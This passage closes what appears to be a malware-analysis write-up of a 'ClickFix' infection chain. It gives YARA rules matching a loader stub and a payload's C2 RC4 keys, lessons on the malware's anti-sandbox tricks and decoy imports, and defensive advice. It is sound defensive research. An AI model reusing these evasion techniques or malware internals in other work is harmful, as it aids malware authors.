rule ClickFix_XTEA_PE_Loader_Stub
{
    strings:
        $entry = { EB 15 50 E8 0A 00 00 00 48 83 E8 08 48 01 04 24 58 C3 48 8B 04 24 C3 }
        $k32   = { 02 9F E6 6A }   // crc32("kernel32.dll")
        $ntdll = { 40 5E C0 84 }   // crc32("ntdll.dll")
        $delta = { B9 79 37 9E }   // XTEA delta
    condition:
        $entry at 0 and 2 of ($k32, $ntdll, $delta)
}

rule ClickFix_Stage6_Payload_Keys
{
    meta:
        description = "Final payload: plaintext RC4 keys in .data (C2 traffic, Chrome and C2 string tables)"
    strings:
        $c2_rc4  = { 10 DD A8 7D 12 4C 6C 60 36 8B 7B 81 4D AD 02 79 C3 C7 F0 3E 86 D5 8D F8 D9 45 85 23 B2 4E A1 }
        $tbl_k1  = { 44 01 CF 6F A8 A1 AE D1 19 74 F2 21 6B 0B 2E 81 }
        $tbl_k2  = { B6 E5 14 4A 2C 2A F2 4A FA 63 58 BD 42 8E 4B 82 }
        $tbl_k3  = { 25 8A F1 66 30 61 F8 70 02 04 76 5C 01 14 A9 B4 }
    condition:
        uint16(0) == 0x5A4D and 2 of them
}
```

## Lessons learned

1. **Check what you're looking at before you reverse it.** Twice in this chain, "impossible obfuscation" turned out to be something way simpler: AES ciphertext in IDA, and a whole memory image stored backwards. Both times the fix was checking structure, not reading harder: entropy, size versus block size, and whether the epilogues make sense backwards.
2. **Don't trust negative results.** "No crypto constants found" sounded like a custom cipher. It was standard AES in a reversed image.
3. **Hook at the boundary where secrets cross into an API.** The emulator crashed on an anti-emulation fault. Didn't matter, because the key had already gone through `CryptImportKey`.
4. **Decoy imports are cheap and they work.** 296 imports that never run make any import-based verdict meaningless. Cross-references into encrypted data were way more useful than the import table.
5. **Sandboxes would've said "benign".** A hosting-ASN check, CPU-burn loops and a deliberate fault are all aimed at automated analysis.
6. **Small environment details break your analysis.** `curl` vs `curl.exe`, and per-visit tokens that expire, both looked like "the server is down".
7. **Defence still has easy wins.** Every layer started with a user pasting a command into Win+R. Run-dialog monitoring, Script Block Logging, and teaching people that *no real CAPTCHA ever asks you to open Run* would each have stopped this at step one.

## Appendix: reproduce it

The full static unpacker for Stage 6 (`unpack_stage6.py`), the RC4/table/Feistel string decoders, and the cross-reference script are about 300 lines of Python using `pefile`, `capstone` and `cryptography`. Run against the hashes above, they reproduce every artifact in this post without executing any of it.
